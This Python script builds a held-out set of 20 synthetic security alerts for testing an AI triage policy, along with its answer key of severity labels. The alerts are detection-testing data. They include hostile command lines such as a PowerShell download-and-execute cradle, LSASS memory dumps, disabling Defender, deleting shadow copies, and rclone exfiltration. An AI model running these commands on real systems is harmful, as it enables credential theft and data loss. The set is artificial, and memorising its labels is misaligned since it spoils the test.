"""Fourth held-out evaluation set (20 alerts): policy v3 vs v5 on unseen alerts.

Built on 2026-12-04, after policy v5 (v3 plus a history check in code, triage_agents/history_check.py)
was written and frozen. Labels follow the written policy: the severity levels in
triage_agents/severity_policy.py plus the history rules in docs/severity-policy.md. They were
committed before any model ran on these alerts, and checked by a second labeler who saw only the
written rules, the alerts and the history seed: it agreed on all 20 severities (labels_second.json).
Nothing here was used to design v5.

What the set tests:
- Conflict cases (6): a strong or suspicious behavior that history for the SAME behavior fully
  explains, matched by host, hash, IP or a parent domain. Authorized -> low, false alarm ->
  informational.
- Partial cases (2): history explains one behavior, but a new behavior appears. The new behavior is
  judged on its own, so history must not lower the level.
- Control cases (5): history that must NOT lower severity: a file-name-only match with an authorized
  tool (HOLD4-12, HOLD4-14), authorized history on the host for a different behavior (HOLD4-13), a
  past confirmed incident for the same domain (HOLD4-15), and technique-only history (HOLD4-16).
- Regular cases (7) across the levels, to catch side effects.

Eight past alerts were added to data/past_alerts_seed.json for this set (PA-2026-1126..1133).

Usage:  uv run python eval/heldout4/make_alerts.py
"""

from __future__ import annotations

import json
import random
import sys
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent))

from make_alerts import SYS32, conn, dns, explorer, fake_hash, proc, ps_enc, timer  # noqa: E402

from triage_agents.schemas import AlertBundle  # noqa: E402

OUT = HERE / "alerts"
PS = SYS32 + r"\WindowsPowerShell\v1.0\powershell.exe"
CMD = SYS32 + r"\cmd.exe"
RUNDLL32 = SYS32 + r"\rundll32.exe"
WMIPRVSE = SYS32 + r"\wbem\WmiPrvSE.exe"
SYSTEM = "NT AUTHORITY\\SYSTEM"

# Hash shared with the history seed (PA-2026-1128).
MEMPROBE_SHA = fake_hash("hold4-memprobe")


def beacon(rng, pid, ip, domain, src, n=11, period=60, jitter=3, start=10):
    return [conn(t, pid, ip, 443, rng.randint(300, 600), rng.randint(700, 1300), domain, src=src)
            for t in timer(rng, start, n, period, jitter)]


# ---------------------------------------------------------------- conflict: history explains everything

def a01():
    # Authorized red-team beacon on the red-team host (host + domain match PA-2026-1126).
    rng = random.Random(40_101)
    u = "CORP\\redteam-op5"
    agent = r"C:\Users\redteam-op5\AppData\Local\Programs\opsync\opsync.exe"
    return {
        "alert_id": "HOLD4-01", "title": "Per-user program connects out at a fixed interval", "source": "NDR",
        "host": "WS-RT-12", "description": "Regular HTTPS connections from a program in the user profile.",
        "process_events": [explorer(u), proc(4, 6100, 2000, agent, agent, u)],
        "network_connections": beacon(rng, 6100, "198.51.100.212", "sync.rt-c2lab.example", "10.20.9.12"),
        "dns_queries": [dns(9, "sync.rt-c2lab.example", ["198.51.100.212"])],
    }


def a02():
    # Patch team runs commands over WMI on this server (host match PA-2026-1127).
    return {
        "alert_id": "HOLD4-02", "title": "WMI provider started a command shell on a server", "source": "EDR",
        "host": "SRV-PATCH-04", "description": "WmiPrvSE.exe spawned cmd.exe, which ran a script.",
        "process_events": [
            proc(0, 1500, 700, WMIPRVSE, "WmiPrvSE.exe -Embedding", SYSTEM),
            proc(12, 7300, 1500, CMD, r"cmd.exe /c C:\Patching\apply_kb.cmd > C:\Patching\log.txt", SYSTEM),
        ],
    }


def a03():
    # In-house memory tool: this exact file was closed as a false positive (hash match PA-2026-1128).
    return {
        "alert_id": "HOLD4-03", "title": "Packed tool with process-memory imports", "source": "EDR",
        "host": "WS-QA-14", "description": "Static scan of C:\\Tools\\memprobe\\memprobe.exe.",
        "file": {"file_name": "memprobe.exe", "sha256": MEMPROBE_SHA, "size_bytes": 212_992,
                 "file_type": "PE32+ executable (console)", "signed": False,
                 "imports": {"KERNEL32.dll": ["OpenProcess", "VirtualAllocEx", "WriteProcessMemory",
                                              "CreateRemoteThread", "ReadProcessMemory", "CloseHandle"]},
                 "sections": [{"name": "UPX0", "virtual_size": 151_552, "raw_size": 0, "entropy": 0.0},
                              {"name": "UPX1", "virtual_size": 61_440, "raw_size": 60_928, "entropy": 7.86},
                              {"name": ".rsrc", "virtual_size": 4_096, "raw_size": 2_048, "entropy": 3.9}],
                 "strings": ["memprobe 2.1 (QA build)", "usage: memprobe <pid>"]},
    }


def a04():
    # Monitoring agent check-ins: a past false positive for its parent domain (PA-2026-1129).
    rng = random.Random(40_404)
    agent = r"C:\Program Files\NetWatch\nwagent.exe"
    return {
        "alert_id": "HOLD4-04", "title": "Service connects to an external host every two minutes", "source": "NDR",
        "host": "WS-OPS-80", "description": "Small periodic HTTPS sessions from a service.",
        "process_events": [proc(0, 900, 700, SYS32 + r"\services.exe", "services.exe", SYSTEM),
                           proc(2, 4100, 900, agent, f'"{agent}" --service', SYSTEM)],
        "network_connections": beacon(rng, 4100, "203.0.113.205", "eu1.telemetry.netwatch.example",
                                      "10.20.4.80", period=120, jitter=2),
        "dns_queries": [dns(8, "eu1.telemetry.netwatch.example", ["203.0.113.205"])],
    }


def a05():
    # Helpdesk inventory script runs discovery commands on this workstation (host match PA-2026-1130).
    u = "CORP\\helpdesk-svc"
    return {
        "alert_id": "HOLD4-05", "title": "Burst of account and network discovery commands", "source": "EDR",
        "host": "WS-IT-14", "description": "Several discovery commands within two minutes.",
        "process_events": [
            explorer(u),
            proc(5, 3900, 2000, CMD, "cmd.exe /c inventory.cmd", u),
            proc(20, 3910, 3900, SYS32 + r"\whoami.exe", "whoami /all", u),
            proc(41, 3920, 3900, SYS32 + r"\net.exe", "net user /domain", u),
            proc(63, 3930, 3900, SYS32 + r"\ipconfig.exe", "ipconfig /all", u),
            proc(88, 3940, 3900, SYS32 + r"\systeminfo.exe", "systeminfo", u),
        ],
    }


def a06():
    # Authorized external penetration test: same implant server IP as PA-2026-1131, different host.
    rng = random.Random(40_606)
    u = "CORP\\tnguyen"
    dll = r"C:\Users\tnguyen\AppData\Local\Temp\msupd.dll"
    return {
        "alert_id": "HOLD4-06", "title": "rundll32 loaded a temp-folder DLL that calls out regularly",
        "source": "EDR", "host": "WS-FIN-77",
        "description": "rundll32 started from a shortcut and keeps contacting one external address.",
        "process_events": [explorer(u), proc(6, 5200, 2000, RUNDLL32, f"rundll32.exe {dll},Start", u)],
        "network_connections": beacon(rng, 5200, "203.0.113.230", None, "10.20.7.77", period=45, jitter=2),
    }


# ---------------------------------------------------------------- partial: history explains only part

def a07():
    # The red-team host's beacon is authorized (PA-2026-1126), but an LSASS dump is new evidence.
    rng = random.Random(40_707)
    u = "CORP\\redteam-op5"
    agent = r"C:\Users\redteam-op5\AppData\Local\Programs\opsync\opsync.exe"
    return {
        "alert_id": "HOLD4-07", "title": "Interval connections, then a process memory dump", "source": "EDR",
        "host": "WS-RT-12", "description": "A program with regular outbound traffic, followed by a dump command.",
        "process_events": [
            explorer(u),
            proc(4, 6600, 2000, agent, agent, u),
            proc(700, 6610, 6600, CMD, "cmd.exe", u),
            proc(712, 6620, 6610, RUNDLL32,
                 r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 664 C:\Users\Public\l.dmp full", u),
        ],
        "network_connections": beacon(rng, 6600, "198.51.100.212", "sync.rt-c2lab.example", "10.20.9.12"),
        "dns_queries": [dns(9, "sync.rt-c2lab.example", ["198.51.100.212"])],
    }


def a08():
    # WMI commands on this server are approved patching (PA-2026-1127); disabling Defender is not.
    return {
        "alert_id": "HOLD4-08", "title": "WMI-launched shell changed antivirus settings", "source": "EDR",
        "host": "SRV-PATCH-04", "description": "WmiPrvSE.exe started PowerShell, which ran Set-MpPreference.",
        "process_events": [
            proc(0, 1500, 700, WMIPRVSE, "WmiPrvSE.exe -Embedding", SYSTEM),
            proc(14, 7700, 1500, PS,
                 'powershell.exe -NoP -c "Set-MpPreference -DisableRealtimeMonitoring $true; '
                 'Add-MpPreference -ExclusionPath C:\\Windows\\Temp"', SYSTEM),
        ],
    }


# ---------------------------------------------------------------- regular, critical

def a09():
    u = "NT AUTHORITY\\SYSTEM"
    tool = r"C:\Windows\Temp\svc_maint.exe"
    return {
        "alert_id": "HOLD4-09", "title": "Backup catalog and snapshots deleted by an unknown program",
        "source": "EDR", "host": "SRV-FS-09", "description": "A program in Windows\\Temp ran recovery-related commands.",
        "process_events": [
            proc(0, 900, 700, SYS32 + r"\services.exe", "services.exe", u),
            proc(20, 8800, 900, tool, tool, u),
            proc(44, 8810, 8800, SYS32 + r"\wbadmin.exe", "wbadmin delete catalog -quiet", u),
            proc(47, 8820, 8800, SYS32 + r"\vssadmin.exe", "vssadmin delete shadows /all /quiet", u),
        ],
    }


def a10():
    u = "CORP\\kbrooks"
    rclone = r"C:\Users\kbrooks\AppData\Local\Temp\rc\rclone.exe"
    return {
        "alert_id": "HOLD4-10", "title": "Command-line sync tool uploaded a large volume", "source": "NDR",
        "host": "WS-LEG-31", "description": "A sync utility in Temp copied a share to cloud storage.",
        "process_events": [
            explorer(u),
            proc(30, 9100, 2000, rclone,
                 rf"{rclone} copy \\fs01\legal\cases remote:bkp --transfers 8", u),
        ],
        "network_connections": [
            conn(35, 9100, "203.0.113.164", 443, 41_000_000, 90_000, "storage.mega-drop.example", src="10.20.3.31"),
            conn(90, 9100, "203.0.113.164", 443, 38_500_000, 85_000, "storage.mega-drop.example", src="10.20.3.31"),
        ],
        "dns_queries": [dns(34, "storage.mega-drop.example", ["203.0.113.164"])],
    }


# ---------------------------------------------------------------- regular, high

def a11():
    u = "CORP\\eparker"
    word = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    return {
        "alert_id": "HOLD4-11", "title": "Document opened, then a shell downloaded a file", "source": "EDR",
        "host": "WS-SAL-61", "description": "Word started cmd.exe, which started PowerShell.",
        "process_events": [
            explorer(u),
            proc(8, 4700, 2000, word, r'WINWORD.EXE "C:\Users\eparker\Downloads\PO_88412.doc"', u),
            proc(31, 4710, 4700, CMD, "cmd.exe /c powershell -NoP -c \"IEX (New-Object Net.WebClient)"
                                      ".DownloadString('http://198.51.100.71/a.ps1')\"", u),
            proc(32, 4720, 4710, PS, "powershell -NoP -c \"IEX (New-Object Net.WebClient)"
                                     ".DownloadString('http://198.51.100.71/a.ps1')\"", u),
        ],
        "network_connections": [conn(33, 4720, "198.51.100.71", 80, 380, 9_400, src="10.20.6.61")],
    }


# ---------------------------------------------------------------- control: history must not lower

def a12():
    # Same file NAME as the red team's agent (PA-2026-1132), but another host, hash and server.
    rng = random.Random(41_212)
    u = "CORP\\mreyes"
    exe = r"C:\Users\mreyes\AppData\Roaming\rtagent.exe"
    return {
        "alert_id": "HOLD4-12", "title": "Program in the roaming profile connects out at a fixed interval",
        "source": "NDR", "host": "WS-SAL-44", "description": "Regular HTTPS sessions from a per-user program.",
        "process_events": [explorer(u), proc(5, 5800, 2000, exe, exe, u)],
        "network_connections": beacon(rng, 5800, "198.51.100.99", "img.static-cdnhub.example", "10.20.6.44",
                                      period=30, jitter=1),
        "dns_queries": [dns(8, "img.static-cdnhub.example", ["198.51.100.99"])],
    }


def a13():
    # WS-IT-14's authorized history covers discovery commands (PA-2026-1130), not persistence.
    u = "CORP\\helpdesk-svc"
    exe = r"C:\Users\helpdesk-svc\AppData\Local\Temp\updchk.exe"
    return {
        "alert_id": "HOLD4-13", "title": "Logon task registered for a program in Temp", "source": "EDR",
        "host": "WS-IT-14", "description": "schtasks created a task that runs at every logon.",
        "process_events": [
            explorer(u),
            proc(10, 4200, 2000, CMD, "cmd.exe", u),
            proc(17, 4210, 4200, SYS32 + r"\schtasks.exe",
                 f'schtasks /create /tn "Updater Check" /tr "{exe}" /sc onlogon /f', u),
        ],
    }


def a14():
    # procdump64.exe was authorized on LAB-01 (PA-2026-1115); this is a finance workstation.
    u = "CORP\\jwalsh"
    tool = r"C:\Users\jwalsh\Downloads\procdump64.exe"
    return {
        "alert_id": "HOLD4-14", "title": "Sysinternals tool used against a system process", "source": "EDR",
        "host": "WS-FIN-90", "description": "procdump64.exe ran from Downloads with a process name argument.",
        "process_events": [
            explorer(u),
            proc(12, 5600, 2000, CMD, "cmd.exe", u),
            proc(19, 5610, 5600, tool, f"{tool} -accepteula -ma lsass.exe C:\\Users\\jwalsh\\out.dmp", u),
        ],
    }


def a15():
    # The domain belongs to a past CONFIRMED infostealer (PA-2026-1133): raises confidence only.
    rng = random.Random(41_515)
    u = "CORP\\lpatel"
    exe = r"C:\Users\lpatel\AppData\Local\NoteSync\notesync.exe"
    return {
        "alert_id": "HOLD4-15", "title": "Note-taking app contacts its API at a fixed interval", "source": "NDR",
        "host": "WS-HR-52", "description": "Periodic HTTPS sessions from a per-user application.",
        "process_events": [explorer(u), proc(3, 4900, 2000, exe, exe, u)],
        "network_connections": beacon(rng, 4900, "198.51.100.140", "api.cloudnote-sync.example", "10.20.8.52",
                                      period=90, jitter=4),
        "dns_queries": [dns(6, "api.cloudnote-sync.example", ["198.51.100.140"])],
    }


def a16():
    # DGA-like lookups; past DGA alerts exist elsewhere, but nothing matches this host or names.
    rng = random.Random(41_616)
    alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
    names = ["".join(rng.choice(alphabet) for _ in range(rng.randint(13, 17))) + ".example" for _ in range(10)]
    return {
        "alert_id": "HOLD4-16", "title": "Run of failed lookups for random-looking names", "source": "DNS sensor",
        "host": "WS-MKT-71", "description": "Ten unfamiliar names looked up in ninety seconds; none resolved.",
        "dns_queries": [dns(4 + 9 * i, n) for i, n in enumerate(names)],
    }


# ---------------------------------------------------------------- regular, medium / low / informational

def a17():
    u = "CORP\\dsmith"
    enc = ps_enc("Get-ChildItem $env:USERPROFILE\\Documents -Recurse | Measure-Object")
    return {
        "alert_id": "HOLD4-17", "title": "Encoded PowerShell started by a command shell", "source": "EDR",
        "host": "WS-ENG-66", "description": "PowerShell ran with an encoded command and a hidden window.",
        "process_events": [
            explorer(u),
            proc(9, 3500, 2000, CMD, "cmd.exe", u),
            proc(15, 3510, 3500, PS, f"powershell.exe -NoP -W Hidden -Enc {enc}", u),
        ],
    }


def a18():
    return {
        "alert_id": "HOLD4-18", "title": "Packed executable in a download folder", "source": "EDR",
        "host": "WS-SUP-22", "description": "Static scan of C:\\Users\\bking\\Downloads\\invoice_viewer.exe.",
        "file": {"file_name": "invoice_viewer.exe", "sha256": fake_hash("hold4-18"), "size_bytes": 301_056,
                 "file_type": "PE32 executable (GUI)", "signed": False,
                 "imports": {"KERNEL32.dll": ["LoadLibraryA", "GetProcAddress", "VirtualProtect", "ExitProcess"]},
                 "sections": [{"name": "UPX0", "virtual_size": 245_760, "raw_size": 0, "entropy": 0.0},
                              {"name": "UPX1", "virtual_size": 98_304, "raw_size": 97_792, "entropy": 7.91},
                              {"name": ".rsrc", "virtual_size": 8_192, "raw_size": 6_144, "entropy": 4.2}],
                 "strings": ["Invoice Viewer", "Open file"]},
    }


def a19():
    return {
        "alert_id": "HOLD4-19", "title": "Unsigned reporting utility with an embedded address", "source": "EDR",
        "host": "WS-ACC-28", "description": "Static scan of C:\\Users\\nrossi\\Desktop\\month_end.exe.",
        "file": {"file_name": "month_end.exe", "sha256": fake_hash("hold4-19"), "size_bytes": 61_440,
                 "file_type": "PE32+ executable (console)", "signed": False,
                 "imports": {"KERNEL32.dll": ["CreateFileW", "ReadFile", "WriteFile", "GetProcAddress",
                                              "LoadLibraryW", "ExitProcess"]},
                 "sections": [{"name": ".text", "virtual_size": 36_864, "raw_size": 36_864, "entropy": 6.0},
                              {"name": ".rdata", "virtual_size": 16_384, "raw_size": 16_384, "entropy": 4.8},
                              {"name": ".data", "virtual_size": 4_096, "raw_size": 4_096, "entropy": 1.9}],
                 "strings": ["http://198.51.100.33/report/upload", "month_end.csv", "Totals"]},
    }


def a20():
    return {
        "alert_id": "HOLD4-20", "title": "Network-capable imports in a Windows utility", "source": "EDR",
        "host": "WS-HR-48", "description": "Static scan of C:\\Windows\\System32\\certutil.exe requested by an analyst.",
        "file": {"file_name": "certutil.exe", "sha256": fake_hash("hold4-20"), "size_bytes": 1_662_976,
                 "file_type": "PE32+ executable (console)", "signed": True,
                 "imports": {"WININET.dll": ["InternetOpenW", "InternetReadFile"],
                             "CRYPT32.dll": ["CryptDecodeObjectEx", "CertOpenStore"],
                             "KERNEL32.dll": ["CreateFileW", "WriteFile"]},
                 "sections": [{"name": ".text", "virtual_size": 950_272, "raw_size": 950_272, "entropy": 6.3},
                              {"name": ".rdata", "virtual_size": 520_192, "raw_size": 520_192, "entropy": 5.2},
                              {"name": ".rsrc", "virtual_size": 151_552, "raw_size": 151_552, "entropy": 4.5}],
                 "strings": ["CertUtil", "Microsoft Corporation", "-urlcache"]},
    }


LABELS = {
    # conflict: history for the same behavior explains everything
    "HOLD4-01": {"severity": "low", "techniques": ["T1071.001"],
                 "why": "Red-team operator host beaconing to the same red-team server (domain and IP) as the "
                        "authorized exercise PA-2026-1126; low, confirm the exercise is current."},
    "HOLD4-02": {"severity": "low", "techniques": ["T1047"],
                 "why": "WMI-launched patch script on the patch staging server, where WMI execution is approved "
                        "patching (PA-2026-1127); low, confirm the change window."},
    "HOLD4-03": {"severity": "informational", "techniques": [],
                 "why": "This exact file (same hash) was closed as a false positive for packing and injection "
                        "imports (PA-2026-1128)."},
    "HOLD4-04": {"severity": "informational", "techniques": [],
                 "why": "Monitoring agent checking in to its vendor's telemetry domain, closed as a false "
                        "positive before (PA-2026-1129)."},
    "HOLD4-05": {"severity": "low", "techniques": ["T1033", "T1087.002", "T1016", "T1082"],
                 "why": "Helpdesk inventory script on the helpdesk host, the same discovery commands authorized "
                        "before (PA-2026-1130); low, confirm."},
    "HOLD4-06": {"severity": "low", "techniques": ["T1218.011", "T1071.001"],
                 "why": "rundll32 implant calling the external pentest server 203.0.113.230 (authorized engagement "
                        "PA-2026-1131, through Dec 15); low, confirm this host is in scope."},
    # partial: history explains one behavior; the new one is judged on its own
    "HOLD4-07": {"severity": "critical", "techniques": ["T1071.001", "T1003.001"],
                 "why": "The beacon is the authorized red-team channel, but the LSASS dump is new evidence no past "
                        "alert covers: credential theft is critical."},
    "HOLD4-08": {"severity": "high", "techniques": ["T1047", "T1685"],
                 "why": "WMI execution is approved patching here, but disabling Defender and adding an exclusion "
                        "is not part of that history: defense tampering is high."},
    # regular
    "HOLD4-09": {"severity": "critical", "techniques": ["T1490"],
                 "why": "Unknown program in Windows\\Temp deleted the backup catalog and all shadow copies: "
                        "ransomware precursor."},
    "HOLD4-10": {"severity": "critical", "techniques": ["T1567.002"],
                 "why": "rclone from Temp copied a legal file share to cloud storage, about 80 MB out: exfiltration."},
    "HOLD4-11": {"severity": "high", "techniques": ["T1204.002", "T1059.001", "T1105"],
                 "why": "Word document started a shell that downloaded and ran a remote script; no impact yet."},
    # control: history must not lower these
    "HOLD4-12": {"severity": "high", "techniques": ["T1071.001"],
                 "why": "Steady 30-second beacon from a per-user program. Its file name matches an old red-team "
                        "agent (PA-2026-1132), but the host, server and exercise differ, and a file name proves "
                        "nothing (control)."},
    "HOLD4-13": {"severity": "high", "techniques": ["T1053.005"],
                 "why": "Logon task for a program in Temp. The host's authorized history covers discovery "
                        "commands, not persistence (control)."},
    "HOLD4-14": {"severity": "critical", "techniques": ["T1003.001"],
                 "why": "procdump against LSASS from Downloads on a finance workstation. procdump was authorized "
                        "only on the lab host (PA-2026-1115); a tool name does not carry that over (control)."},
    "HOLD4-15": {"severity": "high", "techniques": ["T1071.001"],
                 "why": "Beacon to the domain of a confirmed infostealer incident (PA-2026-1133): raises "
                        "confidence, severity stays high (control)."},
    "HOLD4-16": {"severity": "medium", "techniques": ["T1568.002"],
                 "why": "Failed lookups of random-looking names; past DGA alerts elsewhere don't match this host "
                        "or these names (control)."},
    # regular
    "HOLD4-17": {"severity": "medium", "techniques": ["T1059.001", "T1027.010", "T1564.003"],
                 "why": "Hidden, encoded PowerShell that only counts files: obfuscation alone."},
    "HOLD4-18": {"severity": "medium", "techniques": ["T1027.002"],
                 "why": "UPX-packed unsigned executable in Downloads, nothing else: packing alone."},
    "HOLD4-19": {"severity": "low", "techniques": [],
                 "why": "Unsigned utility with an embedded URL string: weak signals only."},
    "HOLD4-20": {"severity": "informational", "techniques": [],
                 "why": "Signed certutil.exe in System32; network and crypto imports are its job."},
}

SUBSETS = {"conflict": ["HOLD4-01", "HOLD4-02", "HOLD4-03", "HOLD4-04", "HOLD4-05", "HOLD4-06"],
           "partial": ["HOLD4-07", "HOLD4-08"],
           "control": ["HOLD4-12", "HOLD4-13", "HOLD4-14", "HOLD4-15", "HOLD4-16"]}

BUILDERS = [a01, a02, a03, a04, a05, a06, a07, a08, a09, a10,
            a11, a12, a13, a14, a15, a16, a17, a18, a19, a20]


def main() -> None:
    OUT.mkdir(parents=True, exist_ok=True)
    for build in BUILDERS:
        alert = build()
        AlertBundle.model_validate(alert)
        (OUT / f"{alert['alert_id']}.json").write_text(json.dumps(alert, indent=1) + "\n", encoding="utf-8", newline="\n")
    (HERE / "labels.json").write_text(json.dumps(LABELS, indent=1) + "\n", encoding="utf-8", newline="\n")
    (HERE / "subsets.json").write_text(json.dumps(SUBSETS, indent=1) + "\n", encoding="utf-8", newline="\n")
    print(f"wrote {len(BUILDERS)} alerts, eval/heldout4/labels.json and subsets.json")


if __name__ == "__main__":
    main()
